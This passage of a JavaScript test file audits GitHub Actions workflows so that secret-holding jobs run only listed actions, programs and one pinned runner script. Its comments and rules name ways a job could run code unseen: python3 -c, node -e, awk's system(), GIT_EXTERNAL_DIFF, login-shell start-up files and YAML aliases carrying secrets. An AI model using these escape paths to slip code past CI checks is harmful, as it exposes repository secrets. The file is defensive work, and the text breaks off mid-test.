const KEY_HOLDER_COPIES = [
	{
		workflow: 'ci.yml',
		command: 'bash "$RUNNER_TEMP/ci-runner-free" "$RUNNER_LABEL" "$MORE_LABEL" "$APP" "$ENGINE" "$RELAY" "$IPHONE" <"$answer"',
		copy: 'scripts/ci-runner-free',
		step: [
			'- id: runner',
			'env:',
			'RUNNER_LABEL: ${{ vars.CI_MAC_RUNNER }}',
			'MORE_LABEL: ${{ vars.CI_MAC_RUNNER_MORE }}',
			'APP: ${{ steps.files.outputs.app }}',
			'ENGINE: ${{ steps.files.outputs.engine }}',
			'RELAY: ${{ steps.files.outputs.relay }}',
			'IPHONE: ${{ steps.files.outputs.iphone }}',
			'run: |',
			'word=',
			'answer="$RUNNER_TEMP/ci-runners.json"',
			"# No answer file: not asked (a push, or a pull request that is not the owner's), or it did not answer, which",
			"# the step above said. Either way nothing goes to the owner's runner.",
			'if [[ -f $answer ]]; then',
			"if [[ $(git cat-file -t 'HEAD^1:scripts/ci-runner-free' 2>/dev/null) != blob ]]; then",
			'echo "The commit this one is merged on has no scripts/ci-runner-free: every macOS job on GitHub\'s runners."',
			"elif git cat-file blob 'HEAD^1:scripts/ci-runner-free' >\"$RUNNER_TEMP/ci-runner-free\"; then",
			'word=$(bash "$RUNNER_TEMP/ci-runner-free" "$RUNNER_LABEL" "$MORE_LABEL" "$APP" "$ENGINE" "$RELAY" "$IPHONE" <"$answer") || word=',
			'fi',
			'fi',
			'rm -f "$answer" "$RUNNER_TEMP/ci-runner-free"',
			"# Only the one word the jobs below read, and only a job's name: nothing of the answer is written out.",
			'case $word in',
			'iphone | app | engine | relay) ;;',
			'*)',
			'[[ -z $word ]] || echo "The answer was \'$word\', which is no job\'s name: every macOS job on GitHub\'s runners."',
			'word=',
			';;',
			'esac',
			'printf \'runner=%s\\n\' "$word" >>"$GITHUB_OUTPUT"',
		],
		names: /(?<![\w/.-])ci-runner-free\b|RUNNER_TEMP[}"']*\/+ci-runner-free/,
		// The job's own functions, by name: a call to one counts as the function's only after its definition at the top
		// of the same script (the security read of #1196).
		functions: ['usage', 'phone_reads', 'need', 'iphone_workflow_only'],
		// The shell reader does not follow Ruby. Allow just this invocation in ci-changes, and hold the complete
		// data-only parser to the reviewed source. Do not extend this exception to ruby -e or another program.
		ruby: {
			caller: 'scripts/ci-changes',
			file: 'scripts/ci-workflow-diff.rb',
			sha256: 'ba0bda07fdb1a744210ab3a44e42fcb98e8e86beea8f4623e9b716a6b48d544a',
			invocation: `env ${RUBY_CLEAN_ENV} timeout ${RUBY_WORKFLOW_TIMEOUT} >"$workflow_answer" 2>"$workflow_errors" || return 1`,
		},
		why: "main's own scripts/ci-runner-free, written out of git's objects of the commit this one is merged on",
		// The programs and builtins the job may run by name, its own functions aside (#1186): those it runs today, each
		// with null for any words, or the one way it is run, its words as written. Any other could run git, or a script
		// nothing follows, without naming git where `follow` sees it: python3 -c, node -e, find -exec, awk's system(),
		// sed's e. bash runs only what `follow` follows, or what it refuses.
		programs: {
			git: null, bash: null, echo: null, printf: null, rm: null, set: null, export: null, exit: null, local: null, shopt: null, return: null,
			shift: null, ':': null, trap: null, read: null, continue: null, mktemp: null, true: null, tr: null, cmp: null,
			env: [`${RUBY_CLEAN_ENV} timeout ${RUBY_WORKFLOW_TIMEOUT}`],
			timeout: [RUBY_WORKFLOW_TIMEOUT],
			ruby: [RUBY_WORKFLOW_ARGS],
			curl: ['--config - --silent --show-error --fail --max-time 5 --output "$RUNNER_TEMP/ci-runners.json" "$GITHUB_API_URL/repos/$GITHUB_REPOSITORY/actions/runners?per_page=100"'],
			sed: ["-e 's/^[[:space:]]*//' -e 's/[[:space:]]*$//' app/VERSION"],
		},
	},
];

/** Where `step` stands in `text`, as the numbers of its first and last lines: its lines, each without its indentation,
 * one after the other once blank lines and YAML's comments are left out, starting a step (`      - `) and followed by
 * nothing deeper than a step's dash. A line of a block's text (a `run: |` script's) is never left out, blank or starting
 * with `#`, but for the blank lines at its end: inside a here-document either would be text the script uses (#1160).
 * Every place, so that the caller can ask for exactly one. */
const stepAt = (text, step) => {
	const all = text.split('\n');
	const structural = new Set(structuralLines(text).map(({ number }) => number - 1));
	// A blank line belongs to a block's text when the next line that is not blank does.
	const inBlock = i => {
		if (structural.has(i)) return false;
		if (all[i].trim() !== '') return true;
		const next = all.findIndex((line, k) => k > i && line.trim() !== '');
		return next >= 0 && !structural.has(next);
	};
	const lines = all.flatMap((line, i) => (inBlock(i) || (line.trim() !== '' && !/^\s*#/.test(line)) ? [{ line, trimmed: line.trim(), number: i + 1 }] : []));
	return lines.flatMap((first, i) => {
		if (!/^ {6}- /.test(first.line) || !step.every((line, k) => lines[i + k]?.trimmed === line)) return [];
		const after = lines[i + step.length];
		if (after && /^ */.exec(after.line)[0].length > 6) return [];
		return [[first.number, lines[i + step.length - 1].number]];
	});
};

/** What the jobs of `workflow` that hold a key load besides their own steps, each naming its line: an action not on
 * KEY_HOLDER_ACTIONS, or given other inputs there (or an entry no longer used, or a job that holds a key with no entry),
 * or given an env: of its own; a container or services; an env: written as one expression; and a line of the job, of
 * the workflow outside its jobs, or of a script the job runs that sets or writes a name of LOADS_CODE. In the job that
 * runs the copy of KEY_HOLDER_COPIES, also what reaches that step besides its own lines: an env: of the job's or the
 * workflow's, and anything run before it that could change what git reads there. `unfollowed` are the scripts that could
 * not be followed, as `follow` says. */
function loadedBesideSteps(workflow, text, readScript) {
	const faults = [];
	const unfollowed = [];
	const file = `.github/workflows/${workflow}`;
	const all = jobs(text);
	const top = workflowPermissions(text);
	const holders = [...all].filter(([, j]) => holdsAKey(j, top));
	const listed = KEY_HOLDER_ACTIONS[workflow] ?? {};
	for (const name of Object.keys(listed)) {
		if (!holders.some(([other]) => other === name)) faults.push(`${file}: the job ${name} is on KEY_HOLDER_ACTIONS but holds no key (or is gone): take it off`);
	}
	// A secret given to the whole workflow, by its own `env:` or anything else outside its jobs, reaches every job, which
	// a job's own lines do not show: refused outright in every workflow, as release.yml's checks refuse it there, rather
	// than counting every job as holding a key, which no real workflow needs (#1136).
	const { around } = readJobs(text);
	if (namesSecrets(around)) faults.push(`${file}: the workflow names a secret outside its jobs, which gives it to every job: give it in the env: of the one step that needs it`);
	if (!holders.length) return { faults, unfollowed };
	// The workflow's own `env:` and `defaults:` reach every job, wherever they stand. Its `defaults:` could give every
	// step another folder or shell than the one followed here: refused where a job holds a key, as release.yml's are.
	const usesRuby = workflow === 'ci.yml';
	faults.push(...loadsCode(around, file, 1, false, false, true, usesRuby));
	around.split('\n').forEach((line, i) => {
		if (/^defaults:/.test(line)) faults.push(`${file}:${i + 1}: ${line.trim()}: the workflow's own defaults, which this check does not read: give the job its defaults: (defaults:, run:, working-directory:) or the step its working-directory:`);
	});
	// What YAML sets in a way the lines above cannot read, or for an action rather than a shell (#1160): an env: as one
	// expression could set any name from a value; an INPUT_ name reaches an action as one of its inputs.
	const yamlFaults = (lines, first) => lines.forEach((line, i) => {
		if (/^\s*#/.test(line)) return;
		const where = `${file}:${first + i}: ${line.trim()}`;
		const env = /^(?: {4}| {6}- | {8}|)env:(.*)$/.exec(bare(line))?.[1].trim();
		if (env && env !== '{}') faults.push(`${where}: an env: written as one expression, which could set any name, those of LOADS_CODE among them, from a value: write each name on a line of its own below env:`);
		const input = /^\s*(?:- )?(["']?)(INPUT_\w*)\1\s*:/.exec(line)?.[2];
		if (input) faults.push(`${where}: sets ${input}, which an action reads as one of its inputs: give the action what it needs in with:, held on KEY_HOLDER_ACTIONS`);
	});
	yamlFaults(around.split('\n'), 1);
	const copies = KEY_HOLDER_COPIES.filter(c => c.workflow === workflow);
	const copied = new Map(copies.map(c => [c, 0]));
	const blocks = new Map(copies.map(c => [c, stepAt(text, c.step)]));
	const workflowComments = yamlComments(text);
	for (const c of copies) {
		const at = blocks.get(c);
		if (at.length !== 1) faults.push(`${file}: the step excepted for ${c.why}, which writes the copy and runs it, is there ${at.length} times as KEY_HOLDER_COPIES holds it, not once: any change to that step must change its copy in KEY_HOLDER_COPIES in the same change, where a reviewer reads it`);
		text.split('\n').forEach((line, i) => {
			if (workflowComments[i] || !c.names.test(line) || at.some(([from, to]) => i + 1 >= from && i + 1 <= to)) return;
			faults.push(`${file}:${i + 1}: ${line.trim()}: names the copy excepted for ${c.why} outside the step that writes and runs it: leave it to that step`);
		});
	}
	for (const [name, j] of holders) {
		const actions = listed[name];
		if (!actions) faults.push(`${file}: the job ${name} holds a key but has no list of its actions on KEY_HOLDER_ACTIONS: add the job with the actions it uses`);
		const used = new Set();
		// Every line that names an action, as the floor reads them, is a step actionSteps reads.
		const steps = actionSteps(j);
		j.body.forEach((line, i) => {
			if (!/^\s*#/.test(line) && USES.test(line) && !steps.some(step => step.line === j.first + i)) faults.push(`${file}:${j.first + i}: ${line.trim()}: an action this check cannot read as a step's: write it as a step, \`      - uses: …\` with its with: below it`);
		});
		for (const step of steps) {
			const where = `${file}:${step.line}: ${step.uses}`;
			const same = (actions ?? []).filter(entry => entry.uses === step.uses);
			const entry = same.find(entry => !step.fault && entry.with.length === step.with.length && entry.with.every((line, i) => line === step.with[i]));
			if (entry) used.add(entry);
			else if (actions && same.length) faults.push(`${where}: given inputs the job ${name} does not have for it on KEY_HOLDER_ACTIONS: ${step.fault ?? (step.with.join('; ') || 'none')}; hold them there, as the workflow gives them, in the same change`);
			else if (actions) faults.push(`${where}: an action the job ${name}, which holds a key, does not have on KEY_HOLDER_ACTIONS: add it there, by name and commit, with its inputs, in the same change`);
			if (step.env) faults.push(`${file}:${step.env.line}: ${step.env.text}: an action's step with an env: of its own, which reaches the action as its environment, an INPUT_ name as one of its inputs: give the action what it needs in with:, held on KEY_HOLDER_ACTIONS`);
		}
		for (const entry of actions ?? []) if (!used.has(entry)) faults.push(`${file}: ${entry.uses}, with ${entry.with.join('; ') || 'no inputs'}, is on KEY_HOLDER_ACTIONS for the job ${name}, which no longer uses it so: take it off`);
		// Someone else's image, which every step would run in, or services beside the job (#1160).
		j.body.forEach((line, i) => {
			const key = /^ {4}(container|services):/.exec(line)?.[1];
			if (key) faults.push(`${file}:${j.first + i}: ${line.trim()}: a job that holds a key run ${key === 'container' ? 'in a container, whose image every step runs in' : 'beside services, images of their own'}: run it on the runner itself, with no ${key}:`);
		});
		yamlFaults(j.body, j.first);
		faults.push(...loadsCode(j.body.join('\n'), file, j.first, false, false, true, usesRuby));
		const read = runScripts(j, file, { readDefaults: workflow !== 'release.yml' });
		const followed = follow(read.sources, readScript);
		unfollowed.push(...read.faults, ...namedFaults(followed));
		const scripts = new Map(followed.scripts);
		for (const fault of followed.faults) {
			// The excepted command, run from inside its block, which must be there once.
			const c = copies.find(c => fault.includes(`: ${c.command}: `) && blocks.get(c).some(([from, to]) => {
				const line = Number(/^[^:]+:(\d+):/.exec(fault)?.[1]);
				return line >= from && line <= to;
			}));
			if (!c) {
				unfollowed.push(fault);
				continue;
			}
			copied.set(c, copied.get(c) + 1);
			const more = follow([{ file, code: `bash ${c.copy}`, cwd: '.', line: 1 }], readScript);
			unfollowed.push(...more.faults);
			for (const [path, script] of more.scripts) scripts.set(path, script);
		}
		// The job that runs a copy: what reaches that step besides its own lines, which KEY_HOLDER_COPIES holds (#1160).
		for (const c of copies.filter(c => blocks.get(c).some(([from, to]) => from >= j.first && to < j.first + j.body.length))) {
			// An env: of the job's or the workflow's, a GIT_DIR among them, reaches the step as its own env: does.
			j.body.forEach((line, i) => {
				if (/^ {4}env:/.test(line)) faults.push(`${file}:${j.first + i}: ${line.trim()}: the job ${name}, which runs the step excepted for ${c.why}, has an env: of its own, which reaches that step (a GIT_ name would point its git elsewhere): give each step its own env:`);
			});
			around.split('\n').forEach((line, i) => {
				if (/^env:/.test(line)) faults.push(`${file}:${i + 1}: ${line.trim()}: the workflow's own env, which reaches the step excepted for ${c.why} (a GIT_ name would point its git elsewhere): give each step its own env:`);
			});
			// What runs in the job could change what git reads at HEAD^1: a git command that writes (replace, update-ref,
			// commit, reset, config), one given an option before its command, an --output, or any line naming git's folder.
			const beforeRead = `, before the step excepted for ${c.why} reads HEAD^1:${c.copy}`;
			if (c.ruby) {
				const source = readScript(c.ruby.file);
				if (source === null || createHash('sha256').update(source).digest('hex') !== c.ruby.sha256) {
					faults.push(`${c.ruby.file}: differs from the Ruby parser held by KEY_HOLDER_COPIES: review its entire source before updating its digest${beforeRead}`);
				}
			}
			for (const { where, words } of followed.git) {
				const why = words[0] === null || words.some(word => word === null) ? 'a git command this check cannot resolve'
					: !READ_ONLY_GIT.has(words[0]) ? `git ${words[0]}, which is not among the commands that only read (${[...READ_ONLY_GIT].join(', ')})`
					: words.some(word => word.startsWith('--output')) ? 'git with --output, which writes a file' : null;
				if (why) faults.push(`${where}: ${why}${beforeRead}`);
			}
			for (const [path, { text: script, type }] of followed.scripts) {
				if (type === 'module' && STARTS_PROGRAMS.test(script)) faults.push(`${path}: a module that can start programs, git among them, as it likes${beforeRead}`);
				const comments = commentLines(script, type === 'module' || type === 'swift');
				script.split('\n').forEach((line, i) => {
					if (!comments[i] && GIT_FOLDER.test(line)) faults.push(`${path}:${i + 1}: ${line.trim().slice(0, 120)}: names git's own folder, which says what HEAD^1: means${beforeRead}`);
				});
			}
			const jobComments = yamlComments(j.text);
			// What else could run git, or a script nothing follows: a program the job does not run today, or a GIT_ name set
			// (GIT_EXTERNAL_DIFF makes git diff run a script of its choosing), in the job's text or a script it runs (#1186).
			// A call is the job's own function's only where the function is one of those held by name, defined at the top
			// of the same script before the call (the security read of #1196): otherwise the shell runs the program. The
			// definition itself reads as a command at its own place.
			const own = p => c.functions.includes(p.name) && followed.functions.some(f => f.scope === p.scope && f.name === p.name && f.top && f.at <= p.at);
			for (const f of followed.functions) {
				if (!c.functions.includes(f.name)) faults.push(`${f.where}: defines a function ${f.name}, which is not among the job ${name}'s own (KEY_HOLDER_COPIES: ${c.functions.join(' ')}): add it there in the same change, where a reviewer reads it${beforeRead}`);
			}
			for (const fn of c.functions) {
				if (!followed.functions.some(f => f.name === fn)) faults.push(`${file}: the function ${fn} is on KEY_HOLDER_COPIES for the job ${name}, which no longer defines it: take it off`);
			}
			for (const p of followed.programs) {
				const { where, name: program, words } = p;
				if (own(p)) continue;
				// A login or interactive shell reads the start-up files of the runner's user, which the job could write.
				if (SHELLS.has(program)) {
					const end = words.findIndex(word => !/^[-+]/.test(word));
					const start = (end < 0 ? words : words.slice(0, end)).find(word => /^-[a-zA-Z]*[il]/.test(word) || word === '--login' || word === '--interactive');
					if (start) faults.push(`${where}: runs ${program} ${start}, which reads the start-up files of the runner's user (~/.bash_profile, ~/.bashrc, ~/.zshrc), which the job could have written${beforeRead}`);
				}
				const allowed = c.programs[program];
				if (c.ruby && (program === 'env' || program === 'ruby' || program === 'timeout')) {
					const line = Number(/^[^:]+:(\d+):/.exec(where)?.[1]);
					const source = scripts.get(c.ruby.caller)?.text.split('\n')[line - 1]?.trim();
					if (!where.startsWith(`${c.ruby.caller}:`) || source !== c.ruby.invocation) {
						faults.push(`${where}: runs ${program} outside its one allowed invocation in ${c.ruby.caller}${beforeRead}`);
					}
				}
				if (allowed === undefined) faults.push(`${where}: runs ${program}, which is not among the programs the job ${name} runs (KEY_HOLDER_COPIES: ${Object.keys(c.programs).join(' ')}), and could run git as it likes${beforeRead}`);
				else if (allowed !== null && !allowed.includes(words.join(' '))) faults.push(`${where}: runs ${program} with words KEY_HOLDER_COPIES does not hold for it (${allowed.join('; ')}), which could make it run git as it likes${beforeRead}`);
			}
			// And the list stays what the job runs.
			for (const [program, allowed] of Object.entries(c.programs)) {
				const runs = followed.programs.filter(p => p.name === program && !own(p));
				if (!runs.length) faults.push(`${file}: ${program} is on KEY_HOLDER_COPIES's programs for the job ${name}, which no longer runs it: take it off`);
				for (const words of allowed ?? []) if (!runs.some(p => p.words.join(' ') === words)) faults.push(`${file}: ${program} ${words} is on KEY_HOLDER_COPIES's programs for the job ${name}, which no longer runs it so: take it off`);
			}
			const setsGit = (text, where, first, yaml) => {
				const lines = text.split('\n');
				const comments = yaml ? yamlComments(text) : commentLines(text, false);
				lines.forEach((line, i) => {
					if (comments[i]) return;
					const readings = [line, line.replace(/["'\\]/g, '')];
					const set = readings.map(reading => GIT_SETTING.exec(reading)).find(Boolean);
					if (set) faults.push(`${where}:${first + i}: ${line.trim().slice(0, 120)}: sets ${/GIT_\w*|XDG_CONFIG_HOME|HOME/.exec(set[0])[0]}, which changes what git reads or runs${beforeRead}`);
				});
			};
			setsGit(j.body.join('\n'), file, j.first, true);
			for (const [path, { text: script, type }] of followed.scripts) if (type === 'shell') setsGit(script, path, 1, false);
			j.body.forEach((line, i) => {
				if (!jobComments[i] && GIT_FOLDER.test(line)) faults.push(`${file}:${j.first + i}: ${line.trim().slice(0, 120)}: names git's own folder, which says what HEAD^1: means${beforeRead}`);
			});
		}
		for (const [path, { text: script, type, zsh }] of scripts) {
			const slashes = type === 'module' || type === 'swift';
			faults.push(...loadsCode(script, path, 1, slashes, zsh, false, usesRuby));
			// Nor does a script the job runs write the copy, the copy itself aside.
			const comments = commentLines(script, slashes);
			for (const c of copies) {
				if (path === c.copy) continue;
				script.split('\n').forEach((line, i) => {
					if (!comments[i] && c.names.test(line)) faults.push(`${path}:${i + 1}: ${line.trim()}: names the copy excepted for ${c.why}: leave it to the step of ${file} that writes and runs it`);
				});
			}
		}
	}
	for (const [c, times] of copied) {
		if (times !== 1) faults.push(`${file}: the command excepted for ${c.why} is run ${times} times from its step, not once: read the change, then update KEY_HOLDER_COPIES`);
	}
	return { faults, unfollowed };
}

// ---------------------------------------------------------------------------------------------------------------------
// The floor: main's test as it was before #1118 (origin/main at 26950dc7), every check it made of the files kept, so
// that this test is never weaker than it. Its regular expressions over a job's whole text and over the whole text of the
// scripts it finds still run, on the real files and on every planted fault, beside the structured reading above: a
// change either refuses fails. The only changes: a comment at column 0 no longer ends a job (#1118), and release.yml and
// the scripts are read from the context, so that planted faults reach it. Left out: its four unit tests on fixed strings
// (readPermissions, jobs, namesSecrets, withScripts), which read no file, and whose cases the unit tests above of the
// same functions here hold too. Never weaken it to make it agree with the reading above.

const FLOOR = (() => {
	let releaseText;
	let readScript;
	const read = name => (name === 'release.yml' ? releaseText : readWorkflow(name));
	const readOrThrow = path => {
		const text = readScript(path);
		if (text === null) throw new Error(`no file ${path}`);
		return text;
	};
	const checks = [];
	const test = (name, body) => checks.push([`main's check: ${name}`, body]);

	const USES = /^\s*(?:-\s+)?uses:\s*(\S+)(.*)$/;

	/** The jobs of a workflow, read by indentation as these files are written: each job's own text, `needs`, `permissions`
	 * (an object of scope to access, or null when the job has none of its own) and `environment`. */
	function jobs(text) {
		const lines = text.split('\n');
		const found = new Map();
		let current = null;
		for (const line of lines.slice(lines.indexOf('jobs:') + 1)) {
			const start = /^ {2}([\w-]+):\s*$/.exec(line);
			if (start) found.set(current = start[1], []);
			// #1118: a comment at column 0 no longer ends the job, so that the job runs to the next job's key.
			else if (/^\S/.test(line) && !line.startsWith('#')) current = null;
			else if (current) found.get(current).push(line);
		}
		return new Map([...found].map(([name, body]) => [name, job(body)]));
	}

	function job(body) {
		const text = body.join('\n');
		const needsLine = /^ {4}needs:\s*(.+)$/m.exec(text)?.[1] ?? '';
		const needs = needsLine.replace(/[[\]]/g, '').split(',').map(s => s.trim()).filter(Boolean);
		const permissions = readPermissions(body);
		const environment = /^ {4}environment:\s*(\S+)/m.exec(text)?.[1] ?? null;
		// The job's own lines only, comments left out, so that a comment naming a secret or a command does not count.
		// Trailing comments stay: ` # ` inside a quoted shell argument is no comment.
		const code = body.filter(line => !/^\s*#/.test(line)).join('\n');
		return { text, code, needs, permissions, environment, secrets: namesSecrets(text) };
	}

	/** A job's `permissions:`, as an object of scope to access, or null when the job has none of its own. Read in every
	 * form GitHub takes: a block (at any depth, with comments and blank lines in it), flow style `{ contents: write }`,
	 * `read-all` or `write-all` (as `{ '*': 'read' }` or `{ '*': 'write' }`), quoted keys and values. Anything else it
	 * finds there counts as `write`, under a key that says what could not be read, so that a form this reader does not
	 * know can never pass as less than it is. */
	function readPermissions(body) {
		const key = /^ {4}(["']?)permissions\1\s*:/;
		const at = body.findIndex(line => key.test(line));
		if (at < 0) return null;
		const pair = /^(["']?)([\w-]+)\1\s*:\s*(["']?)([\w-]+)\3$/;
		const permissions = {};
		const add = text => {
			const entry = pair.exec(text.trim());
			if (entry) permissions[entry[2]] = entry[4];
			else permissions[`unreadable: ${text.trim()}`] = 'write';
		};
		const inline = body[at].replace(key, '').replace(/(^|\s)#.*$/, '').trim();
		if (inline) {
			const flow = /^\{(.*)\}$/.exec(inline);
			const all = /^(["']?)(read|write)-all\1$/.exec(inline);
			if (flow) flow[1].split(',').filter(part => part.trim()).forEach(add);
			else if (all) permissions['*'] = all[2];
			else permissions[`unreadable: ${inline}`] = 'write';
			return permissions;
		}
		// A comment or a blank line inside the block does not end it; a line indented no deeper than the key does.
		for (const line of body.slice(at + 1)) {
			if (/^\s*(#.*)?$/.test(line)) continue;
			if (!/^ {5,}\S/.test(line)) break;
			add(line.replace(/\s#.*$/, ''));
		}
		return permissions;
	}

	/** The lines YAML reads as structure: those of a block scalar (`run: |`, `>`) are left out, being a script's text. */
	function structuralLines(text) {
		const out = [];
		let block = null;
		text.split('\n').forEach((line, i) => {
			const indent = /^ */.exec(line)[0].length;
			if (block !== null) {
				if (line.trim() === '' || indent > block) return;
				block = null;
			}
			out.push({ line, number: i + 1 });
			if (/:\s*[|>][-+0-9]*\s*(#.*)?$/.test(line)) block = indent;
		});
		return out;
	}

	/** A YAML anchor (`&name`) or alias (`*name`) where YAML would read one: at the start of a value or an item, or after
	 * `[`, `{` or `,`. An alias copies what its anchor holds, a secret or a permission included, into another job without
	 * its text naming it there. */
	const ANCHOR = /(?:^\s*|[:\-[{,]\s*)[&*][A-Za-z0-9_-]+/;
	const anchors = text =>
		structuralLines(text)
			.filter(({ line }) => !/^\s*#/.test(line))
			.filter(({ line }) => ANCHOR.test(line.replace(/\s#.*$/, '').replace(/(["'])(?:(?!\1).)*\1/g, '""')))
			.map(({ line, number }) => `${number}: ${line.trim()}`);

	/** Whether `text` gives a job any secret: `secrets` anywhere inside an expression (secrets.X, secrets['X'],
	 * toJSON(secrets), over several lines too), or a reusable workflow's `secrets: inherit`. Read on the text as written,
	 * comments included: GitHub expands an expression on any line of a `run:` block, a shell comment's too, and a YAML
	 * comment that holds one only makes this answer yes, never no. */
	function namesSecrets(text) {
		return /\$\{\{(?:(?!\}\})[\s\S])*?\bsecrets\b/.test(text) || /^\s*secrets:\s*inherit\b/m.test(text);
	}

	/** Every job `name` waits for, directly or through others. */
	function before(all, name, seen = new Set()) {
		for (const need of all.get(name)?.needs ?? []) {
			if (!seen.has(need)) {
				seen.add(need);
				before(all, need, seen);
			}
		}
		return seen;
	}

	// Every program that installs packages, builds them or runs one from the registry, by name or by path, up to the end of
	// its command. An allow-list, not a list of what runs scripts: where the keys are, the one command allowed is `npm ci`
	// with --ignore-scripts (build.sh's), so npm exec, npm it, install-test, rebuild, update, a package's own scripts, npx,
	// yarn, pnpm, bun, node-gyp and corepack are all refused, and so is anything npm adds later. Not seen: npm reached
	// some other way, such as `node …/npm-cli.js` or a variable holding its path.
	const PACKAGE_TOOLS = /(?<![\w.-])(?:npm|npx|yarn|pnpm|pnpx|bun|bunx|node-gyp|corepack)(?![\w.-])[^\n;&|)]*/g;
	const withScripts = code =>
		(code.match(PACKAGE_TOOLS) ?? []).filter(command => !/^npm\s+ci\b(?=[^\n]*\s--ignore-scripts(?:=true)?(?![=\w-]))/.test(command));

	test('no workflow uses a YAML anchor or alias: none is used, and an alias would carry a secret or a permission into another job unseen', () => {
		for (const [anchored, expected] of [
			['        env: &notary', true], ['      - env: *notary', true], ['    permissions: *perms', true], ['      - *step', true],
			['      <<: *defaults', true], ['    needs: [*a]', true], ['    x: {a: *b}', true],
			['        run: a && b', false], ['        run: ls pi2-*.dmg', false], ["      - cron: '0 * * * *'", false],
			['    tags: ["v*"]', false], ['        run: echo "*x &y"', false], ['  # &a *b', false], ['        run: |\n          *) echo &x\n          *y', false],
		]) assert.equal(anchors(anchored).length > 0, expected, anchored);
		for (const name of workflows) assert.deepEqual(anchors(read(name)), [], `${name} uses YAML anchors or aliases, which this test refuses`);
	});

	test('every workflow is read', () => {
		assert.ok(workflows.includes('release.yml') && workflows.includes('ci.yml') && workflows.includes('relay.yml'), workflows.join(', '));
	});

	test('every action is pinned to a full commit, with its version beside it', () => {
		const faults = [];
		const commits = new Map();
		for (const name of workflows) {
			read(name).split('\n').forEach((line, i) => {
				const m = USES.exec(line);
				if (!m) return;
				const [, ref, rest] = m;
				const where = `${name}:${i + 1}: ${ref}`;
				// An action of this repository's own is its own commit's.
				if (ref.startsWith('./')) return;
				const pin = /^([\w.-]+\/[\w.-]+(?:\/[^@\s]+)?)@([0-9a-f]{40})$/.exec(ref);
				if (!pin) return faults.push(`${where} is not pinned to a full commit`);
				if (!/^\s+# v\d+(\.\d+)*\b/.test(rest)) faults.push(`${where} has no version beside it (# vN.N.N)`);
				const [, action, commit] = pin;
				const seen = commits.get(action);
				if (seen && seen.commit !== commit) faults.push(`${where} is not the commit ${seen.where} pins`);
				else if (!seen) commits.set(action, { commit, where });
			});
		}
		assert.deepEqual(faults, []);
		assert.ok(commits.size > 0, 'no action found at all: the pattern no longer reads the workflows');
	});

	test('relay.yml: no deploying job runs unless the check of its environment passed first', () => {
		const relay = jobs(read('relay.yml'));
		const checks = [...relay].filter(([, j]) => /node scripts\/check-environment\.mjs "\$ENVIRONMENT"/.test(j.code)).map(([name]) => name);
		assert.equal(checks.length, 1, 'one job checks the environment');
		const check = relay.get(checks[0]);
		assert.equal(check.environment, null, 'the check names no environment, which would create it');
		assert.equal(check.secrets, false);
		assert.deepEqual(check.permissions, { actions: 'read', contents: 'read' });
		assert.match(check.code, /ENVIRONMENT:\s*relay-\$\{\{\s*inputs\.relay\s*\}\}/);
		const deploying = [...relay].filter(([, j]) => j.environment);
		assert.deepEqual(deploying.map(([, j]) => j.environment).sort(), ['relay-development', 'relay-production']);
		for (const [name, j] of deploying) {
			assert.ok(j.needs.includes(checks[0]), `${name} does not wait for ${checks[0]}`);
			// The job's own condition must not run it whatever the jobs it needs did (always(), failure(), !cancelled()).
			assert.doesNotMatch(/^ {4}if:\s*(.+)$/m.exec(j.code)?.[1] ?? '', /always\(\)|failure\(\)|cancelled\(\)/, name);
		}
		assert.match(read('relay.yml'), /^permissions:\s*\{\}\s*(#.*)?$/m);
	});

	let release;
	let holdsKeys;

	test('release.yml: the reader of the jobs finds them', () => {
		assert.deepEqual(holdsKeys.map(name => release.get(name).environment), holdsKeys.map(() => 'release'));
		assert.ok(holdsKeys.length > 0, 'no job holds the release secrets: the reader no longer finds them');
	});

	test('release.yml: the run gives its token nothing, and each job says what its own may do', () => {
		assert.match(read('release.yml'), /^permissions:\s*\{\}\s*(#.*)?$/m);
		// Nor a secret to every job, through the workflow's own `env:` or anything else above the jobs.
		assert.equal(namesSecrets(read('release.yml').split(/^jobs:\s*$/m)[0]), false, 'the workflow names a secret outside its jobs');
		for (const [name, j] of release) assert.ok(j.permissions, `${name} names no permissions of its own`);
	});

	test('release.yml: only the job that drafts can write, and it holds no key and runs nothing of the repository', () => {
		const writers = [...release].filter(([, j]) => Object.values(j.permissions ?? {}).includes('write')).map(([name]) => name);
		const drafts = [...release].filter(([, j]) => /gh release create/.test(j.code)).map(([name]) => name);
		assert.deepEqual(writers, drafts, 'the jobs whose token can write are not just the one that drafts');
		assert.equal(drafts.length, 1);
		const draft = release.get(drafts[0]);
		assert.equal(draft.permissions.contents, 'write');
		assert.deepEqual(Object.keys(draft.permissions).sort(), ['actions', 'contents'], 'the drafting job asks for more than it needs');
		assert.equal(draft.environment, null);
		assert.equal(draft.secrets, false);
		// Nothing of the repository is checked out, so nothing a commit holds runs with that token.
		assert.doesNotMatch(draft.code, /actions\/checkout@|\.\/|\bnode\b|\bnpm\b|\bbash\b|\.sh\b/);
		for (const name of holdsKeys) {
			assert.deepEqual(Object.values(release.get(name).permissions ?? {}).filter(access => access !== 'read'), [], name);
		}
		// It drafts what the build made and checked: it waits for that job, and is handed exactly the files it uploads.
		const build = [...release].filter(([, j]) => /check-release-build\.mts/.test(j.code)).map(([name]) => name);
		assert.equal(build.length, 1);
		assert.ok(before(release, drafts[0]).has(build[0]), `${drafts[0]} does not wait for ${build[0]}`);
		const handed = /uses:\s*actions\/upload-artifact@[\s\S]*?path:\s*\|\n((?:\s+app\/build\/release\/\S+\n)+)/.exec(release.get(build[0]).code)?.[1];
		assert.ok(handed, `${build[0]} hands nothing on`);
		assert.deepEqual(handed.trim().split(/\s+/).map(path => path.replace('app/build/release/', '')).sort(), ['appcast.xml', 'notes.md', 'pi2-*.dmg', 'pi2-*.zip']);
	});

	/** A job's steps, each as its own text. */
	const steps = j => j.text.split(/\n(?= {6}- )/).slice(1);

	test('release.yml: the draft is made from the very upload the signing job reported, not from whatever has its name', () => {
		const [build] = [...release].filter(([, j]) => steps(j).some(step => /uses:\s*actions\/upload-artifact@/.test(step))).map(([name]) => name);
		assert.ok(build, 'no job uploads the build');
		const upload = steps(release.get(build)).find(step => /uses:\s*actions\/upload-artifact@/.test(step));
		const id = /^\s+-?\s*id:\s*([\w-]+)/m.exec(upload)?.[1];
		assert.ok(id, 'the upload step has no id, so its artifact-id cannot be handed on');
		const outputs = /^ {4}outputs:\n((?: {6}.+\n?)+)/m.exec(release.get(build).text)?.[1] ?? '';
		const output = new RegExp(`^ {6}([\\w-]+):\\s*\\$\\{\\{\\s*steps\\.${id}\\.outputs\\.artifact-id\\s*\\}\\}`, 'm').exec(outputs)?.[1];
